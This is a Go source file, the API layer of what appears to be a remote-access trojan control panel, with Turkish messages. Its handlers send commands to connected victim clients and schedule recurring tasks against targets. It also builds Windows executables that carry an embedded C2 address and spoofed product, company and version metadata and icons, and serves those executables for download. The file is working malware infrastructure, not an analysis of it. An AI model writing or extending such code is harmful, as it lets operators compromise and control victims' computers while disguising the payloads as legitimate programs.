package api

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"io/fs"
	"log"
	"net"
	"net/http"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"strings"
	"sync"

	"abricothe/internal/builder"
	"abricothe/internal/c2"
	"abricothe/internal/config"
	"abricothe/internal/tasks"
)

const (
	maxIconSize = 8 << 20  // 8 MB
	maxMetaSize = 1 << 20  // 1 MB
	maxCmdSize  = 64 << 20 // 64 MB
)

var (
	idRe   = regexp.MustCompile(`^[0-9a-f]{16}$`)
	cmdRe  = regexp.MustCompile(`^[A-Za-z0-9_]{1,32}$`)
	b64Re  = regexp.MustCompile(`^[A-Za-z0-9+/]*={0,2}$`)
	bindRe = regexp.MustCompile(`^[A-Za-z0-9\.:_\-]+$`)
)

type Deps struct {
	Root         string
	Store        *config.Store
	C2           *c2.Server
	Tasks        *tasks.Store
	Static       fs.FS
	Log          *log.Logger
	RestartC2    func(port int) error
	RestartPanel func(bind string, port int) error
	AutoPublicIP func() string
}

type Handler struct {
	deps    Deps
	mux     *http.ServeMux
	buildMu sync.Mutex 
}

func New(d Deps) *Handler {
	if d.Log == nil {
		d.Log = log.Default()
	}
	h := &Handler{deps: d, mux: http.NewServeMux()}
	h.mux.HandleFunc("GET /api/state", h.handleState)
	h.mux.HandleFunc("GET /api/settings", h.handleSettingsGet)
	h.mux.HandleFunc("POST /api/settings", h.handleSettingsPost)
	h.mux.HandleFunc("POST /api/cmd", h.handleCmd)
	h.mux.HandleFunc("GET /api/tasks", h.handleTasksList)
	h.mux.HandleFunc("POST /api/tasks", h.handleTasksUpsert)
	h.mux.HandleFunc("DELETE /api/tasks/{id}", h.handleTasksDelete)
	h.mux.HandleFunc("POST /api/tasks/run", h.handleTasksRun)
	h.mux.HandleFunc("GET /api/builder", h.handleBuilder)
	h.mux.HandleFunc("POST /api/build", h.handleBuild)
	h.mux.HandleFunc("GET /dl/", h.handleDownload)
	h.mux.HandleFunc("/", h.handleStatic)
	return h
}

func (h *Handler) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	defer func() {
		if rec := recover(); rec != nil {
			h.deps.Log.Printf("api panic: %v", rec)
			writeErr(w, http.StatusInternalServerError, "sunucu hatası")
		}
	}()
	h.mux.ServeHTTP(w, r)
}


func writeJSON(w http.ResponseWriter, code int, v any) {
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.WriteHeader(code)
	_ = json.NewEncoder(w).Encode(v)
}

func writeErr(w http.ResponseWriter, code int, msg string) {
	writeJSON(w, code, map[string]any{"ok": false, "err": msg})
}

func trimBOM(b []byte) []byte {
	return bytes.TrimPrefix(b, []byte{0xEF, 0xBB, 0xBF})
}


type stateResp struct {
	Bind      string `json:"bind"`
	PanelPort int    `json:"panel_port"`
	C2Port    int    `json:"c2_port"`
	PublicIP  string `json:"public_ip"`
	c2.State
}

func (h *Handler) handleState(w http.ResponseWriter, r *http.Request) {
	cfg := h.deps.Store.Get()
	public := cfg.ExternalIP
	if public == "" && h.deps.AutoPublicIP != nil {
		public = h.deps.AutoPublicIP()
	}
	writeJSON(w, http.StatusOK, stateResp{
		Bind:      cfg.Bind,
		PanelPort: cfg.PanelPort,
		C2Port:    cfg.C2Port,
		PublicIP:  public,
		State:     h.deps.C2.Snapshot(),
	})
}

func (h *Handler) handleSettingsGet(w http.ResponseWriter, r *http.Request) {
	cfg := h.deps.Store.Get()
	writeJSON(w, http.StatusOK, map[string]any{
		"bind":        cfg.Bind,
		"panel_port":  cfg.PanelPort,
		"c2_port":     cfg.C2Port,
		"external_ip": cfg.ExternalIP,
	})
}

func (h *Handler) handleSettingsPost(w http.ResponseWriter, r *http.Request) {
	var in struct {
		Bind       string `json:"bind"`
		PanelPort  int    `json:"panel_port"`
		C2Port     int    `json:"c2_port"`
		ExternalIP string `json:"external_ip"`
	}
	body, err := io.ReadAll(io.LimitReader(r.Body, maxMetaSize))
	if err != nil {
		writeErr(w, http.StatusBadRequest, "gövde okunamadı")
		return
	}
	if err := json.Unmarshal(trimBOM(body), &in); err != nil {
		writeErr(w, http.StatusBadRequest, "geçersiz JSON")
		return
	}
	if in.Bind == "" || !bindRe.MatchString(in.Bind) {
		writeErr(w, http.StatusBadRequest, "geçersiz bind adresi")
		return
	}
	if ip := net.ParseIP(in.Bind); ip == nil {
		writeErr(w, http.StatusBadRequest, "geçersiz bind adresi (IP bekleniyor)")
		return
	}
	if in.PanelPort < 1 || in.PanelPort > 65535 || in.C2Port < 1 || in.C2Port > 65535 {
		writeErr(w, http.StatusBadRequest, "portlar 1-65535 arasında olmalı")
		return
	}

	old := h.deps.Store.Get()
	c2Changed := old.C2Port != in.C2Port
	panelChanged := old.Bind != in.Bind || old.PanelPort != in.PanelPort

	if c2Changed {
		if err := h.deps.RestartC2(in.C2Port); err != nil {
			writeErr(w, http.StatusInternalServerError, err.Error())
			return
		}
	}
	if panelChanged {
		if err := h.deps.RestartPanel(in.Bind, in.PanelPort); err != nil {
			if c2Changed {
				if rerr := h.deps.RestartC2(old.C2Port); rerr != nil {
					h.deps.Log.Printf("c2 geri alınamadı: %v", rerr)
				}
			}
			writeErr(w, http.StatusInternalServerError, err.Error())
			return
		}
	}
	if err := h.deps.Store.Update(func(c *config.Config) {
		c.Bind, c.PanelPort, c.C2Port, c.ExternalIP = in.Bind, in.PanelPort, in.C2Port, in.ExternalIP
	}); err != nil {
		writeErr(w, http.StatusInternalServerError, "config kaydedilemedi: "+err.Error())
		return
	}

	msg := "Ayarlar güncellendi"
	if panelChanged {
		msg = fmt.Sprintf("Ayarlar güncellendi — panel: http://%s:%d", in.Bind, in.PanelPort)
	}
	h.deps.C2.AddEvent("ayarlar güncellendi")
	writeJSON(w, http.StatusOK, map[string]any{"ok": true, "msg": msg})
}


func (h *Handler) handleCmd(w http.ResponseWriter, r *http.Request) {
	var in struct {
		ID      string `json:"id"`
		Cmd     string `json:"cmd"`
		Args    string `json:"args"`
		ArgsB64 string `json:"args_b64"`
	}
	body, err := io.ReadAll(io.LimitReader(r.Body, maxCmdSize))
	if err != nil {
		writeErr(w, http.StatusBadRequest, "gövde okunamadı")
		return
	}
	if err := json.Unmarshal(trimBOM(body), &in); err != nil {
		writeErr(w, http.StatusBadRequest, "geçersiz JSON")
		return
	}
	if !idRe.MatchString(in.ID) {
		writeErr(w, http.StatusBadRequest, "geçersiz istemci id")
		return
	}
	if !cmdRe.MatchString(in.Cmd) {
		writeErr(w, http.StatusBadRequest, "geçersiz komut")
		return
	}
	var argsB64 string
	if in.ArgsB64 != "" {
		if !b64Re.MatchString(in.ArgsB64) {
			writeErr(w, http.StatusBadRequest, "geçersiz args_b64")
			return
		}
		argsB64 = in.ArgsB64
	} else {
		argsB64 = base64.StdEncoding.EncodeToString([]byte(in.Args))
	}

	if info, ok := h.deps.C2.Info(in.ID); ok {
		h.deps.C2.AddEvent(fmt.Sprintf("komut: %s — %s", in.Cmd, info.IP))
	}

	res, err := h.deps.C2.SendCommand(in.ID, in.Cmd, argsB64, c2.CommandTimeout(in.Cmd))
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"ok": false, "err": err.Error()})
		return
	}
	if res.Status == "ERR" {
		msg := string(mustDecode(res.Payload))
		if msg == "" {
			msg = "istemci hatası"
		}
		writeJSON(w, http.StatusOK, map[string]any{"ok": false, "err": msg})
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"ok": true, "b64": res.Payload})
}

func mustDecode(s string) []byte {
	b, err := base64.StdEncoding.DecodeString(s)
	if err != nil {
		return []byte(s)
	}
	return b
}

func (h *Handler) requireTasks(w http.ResponseWriter) bool {
	if h.deps.Tasks == nil {
		writeErr(w, http.StatusServiceUnavailable, "görev servisi yok")
		return false
	}
	return true
}

func (h *Handler) handleTasksList(w http.ResponseWriter, r *http.Request) {
	if !h.requireTasks(w) {
		return
	}
	list := h.deps.Tasks.List()
	if list == nil {
		list = []*tasks.Task{}
	}
	writeJSON(w, http.StatusOK, map[string]any{"tasks": list})
}

func (h *Handler) handleTasksUpsert(w http.ResponseWriter, r *http.Request) {
	if !h.requireTasks(w) {
		return
	}
	var in struct {
		ID          string `json:"id"`
		Target      string `json:"target"`
		Cmd         string `json:"cmd"`
		Args        string `json:"args"`
		IntervalSec int    `json:"interval_sec"`
		Enabled     bool   `json:"enabled"`
	}
	body, err := io.ReadAll(io.LimitReader(r.Body, maxCmdSize))
	if err != nil {
		writeErr(w, http.StatusBadRequest, "gövde okunamadı")
		return
	}
	if err := json.Unmarshal(trimBOM(body), &in); err != nil {
		writeErr(w, http.StatusBadRequest, "geçersiz JSON")
		return
	}
	t := tasks.Task{
		ID:          strings.ToLower(strings.TrimSpace(in.ID)),
		Target:      strings.TrimSpace(in.Target),
		Cmd:         in.Cmd,
		Args:        in.Args,
		IntervalSec: in.IntervalSec,
		Enabled:     in.Enabled,
	}
	var out *tasks.Task
	if t.ID == "" {
		out, err = h.deps.Tasks.Create(&t)
	} else {
		out, err = h.deps.Tasks.Update(t.ID, &t)
	}
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"ok": true, "task": out})
}

func (h *Handler) handleTasksDelete(w http.ResponseWriter, r *http.Request) {
	if !h.requireTasks(w) {
		return
	}
	id := r.PathValue("id")
	if err := h.deps.Tasks.Delete(id); err != nil {
		writeErr(w, http.StatusNotFound, err.Error())
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"ok": true})
}

func (h *Handler) handleTasksRun(w http.ResponseWriter, r *http.Request) {
	if !h.requireTasks(w) {
		return
	}
	var in struct {
		ID string `json:"id"`
	}
	body, err := io.ReadAll(io.LimitReader(r.Body, maxMetaSize))
	if err != nil {
		writeErr(w, http.StatusBadRequest, "gövde okunamadı")
		return
	}
	if err := json.Unmarshal(trimBOM(body), &in); err != nil {
		writeErr(w, http.StatusBadRequest, "geçersiz JSON")
		return
	}
	if in.ID == "" {
		writeErr(w, http.StatusBadRequest, "id gerekli")
		return
	}
	if err := h.deps.Tasks.Run(strings.ToLower(strings.TrimSpace(in.ID))); err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"ok": false, "err": err.Error()})
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"ok": true})
}


func (h *Handler) handleBuilder(w http.ResponseWriter, r *http.Request) {
	ok, gcc, windres := builder.Status()
	writeJSON(w, http.StatusOK, map[string]any{
		"defaults": h.deps.Store.Get().Builder,
		"builds":   builder.Builds(h.deps.Root),
		"compiler": map[string]any{"ok": ok, "gcc": gcc, "windres": windres},
	})
}


func (h *Handler) handleBuild(w http.ResponseWriter, r *http.Request) {
	if !h.buildMu.TryLock() {
		writeJSON(w, http.StatusOK, map[string]any{"ok": false, "log": "önceki build sürüyor, bekleyin"})
		return
	}
	defer h.buildMu.Unlock()

	if err := r.ParseMultipartForm(maxIconSize + maxMetaSize); err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"ok": false, "log": "multipart okunamadı: " + err.Error()})
		return
	}
	meta := h.deps.Store.Get().Builder 
	raw := r.FormValue("meta")
	if strings.TrimSpace(raw) == "" && r.MultipartForm != nil {
		if files := r.MultipartForm.File["meta"]; len(files) > 0 {
			fh, oerr := files[0].Open()
			if oerr != nil {
				writeJSON(w, http.StatusOK, map[string]any{"ok": false, "log": "meta okunamadı: " + oerr.Error()})
				return
			}
			b, rerr := io.ReadAll(io.LimitReader(fh, maxMetaSize+1))
			fh.Close()
			if rerr != nil {
				writeJSON(w, http.StatusOK, map[string]any{"ok": false, "log": "meta okunamadı: " + rerr.Error()})
				return
			}
			raw = string(b)
		}
	}
	if strings.TrimSpace(raw) != "" {
		if len(raw) > maxMetaSize {
			writeJSON(w, http.StatusOK, map[string]any{"ok": false, "log": "meta çok büyük"})
			return
		}
		if err := json.Unmarshal(trimBOM([]byte(raw)), &meta); err != nil {
			writeJSON(w, http.StatusOK, map[string]any{"ok": false, "log": "meta JSON geçersiz: " + err.Error()})
			return
		}
		def := h.deps.Store.Get().Builder
		if strings.TrimSpace(meta.IP) == "" {
			meta.IP = def.IP
		}
		if meta.Port == 0 {
			meta.Port = def.Port
		}
		if strings.TrimSpace(meta.RawURL) == "" {
			meta.RawURL = def.RawURL
		}
		if strings.TrimSpace(meta.AppName) == "" {
			meta.AppName = def.AppName
		}
		if strings.TrimSpace(meta.Assembly.Product) == "" {
			meta.Assembly.Product = def.Assembly.Product
		}
		if strings.TrimSpace(meta.Assembly.Description) == "" {
			meta.Assembly.Description = def.Assembly.Description
		}
		if strings.TrimSpace(meta.Assembly.Company) == "" {
			meta.Assembly.Company = def.Assembly.Company
		}
		if strings.TrimSpace(meta.Assembly.Copyright) == "" {
			meta.Assembly.Copyright = def.Assembly.Copyright
		}
		if strings.TrimSpace(meta.Assembly.FileVersion) == "" {
			meta.Assembly.FileVersion = def.Assembly.FileVersion
		}
		if strings.TrimSpace(meta.Assembly.ProductVersion) == "" {
			meta.Assembly.ProductVersion = def.Assembly.ProductVersion
		}
		if strings.TrimSpace(meta.Assembly.Output) == "" {
			meta.Assembly.Output = def.Assembly.Output
		}
	}

	var icon []byte
	if fh, _, err := r.FormFile("icon"); err == nil {
		defer fh.Close()
		b, rerr := io.ReadAll(io.LimitReader(fh, maxIconSize+1))
		if rerr != nil {
			writeJSON(w, http.StatusOK, map[string]any{"ok": false, "log": "ikon okunamadı: " + rerr.Error()})
			return
		}
		if len(b) > maxIconSize {
			writeJSON(w, http.StatusOK, map[string]any{"ok": false, "log": "ikon çok büyük (en fazla 8MB)"})
			return
		}
		icon = b
	} else if !isMissingFile(err) {
		writeJSON(w, http.StatusOK, map[string]any{"ok": false, "log": "ikon hatası: " + err.Error()})
		return
	}

	out := builder.Build(h.deps.Root, meta, icon)
	if !out.OK {
		h.deps.C2.AddEvent("build hatası")
		writeJSON(w, http.StatusOK, map[string]any{"ok": false, "log": out.Log})
		return
	}
	if err := h.deps.Store.Update(func(c *config.Config) { c.Builder = meta }); err != nil {
		h.deps.Log.Printf("builder varsayılanları kaydedilemedi: %v", err)
	}
	h.deps.C2.AddEvent("build tamamlandı — " + out.File)
	writeJSON(w, http.StatusOK, map[string]any{"ok": true, "file": out.File, "log": out.Log})
}

func isMissingFile(err error) bool {
	return err == http.ErrMissingFile
}

func (h *Handler) handleDownload(w http.ResponseWriter, r *http.Request) {
	name := strings.TrimPrefix(r.URL.Path, "/dl/")
	if name == "" || name != filepath.Base(name) || strings.ContainsAny(name, `/\`) {
		http.NotFound(w, r)
		return
	}
	if !strings.HasSuffix(strings.ToLower(name), ".exe") {
		http.NotFound(w, r)
		return
	}
	full := filepath.Join(h.deps.Root, "build", name)
	absBuild, err := filepath.Abs(filepath.Join(h.deps.Root, "build"))
	if err != nil {
		http.NotFound(w, r)
		return
	}
	absFile, err := filepath.Abs(full)
	if err != nil || !strings.HasPrefix(absFile, absBuild+string(os.PathSeparator)) {
		http.NotFound(w, r)
		return
	}
	st, err := os.Stat(absFile)
	if err != nil || st.IsDir() {
		http.NotFound(w, r)
		return
	}
	w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename="%s"`, name))
	http.ServeFile(w, r, absFile)
}


func (h *Handler) handleStatic(w http.ResponseWriter, r *http.Request) {
	if h.deps.Static == nil {
		http.NotFound(w, r)
		return
	}
	p := path.Clean("/" + r.URL.Path)
	rel := strings.TrimPrefix(p, "/")
	if rel == "" || strings.HasSuffix(r.URL.Path, "/") {
		rel = "index.html"
	}
	if f, err := h.deps.Static.Open(rel); err != nil {
		rel = "index.html"
		if f2, err2 := h.deps.Static.Open(rel); err2 != nil {
			http.NotFound(w, r)
			return
		} else {
			_ = f2.Close()
		}
	} else {
		_ = f.Close()
	}
	http.ServeFileFS(w, r, h.deps.Static, rel)
}
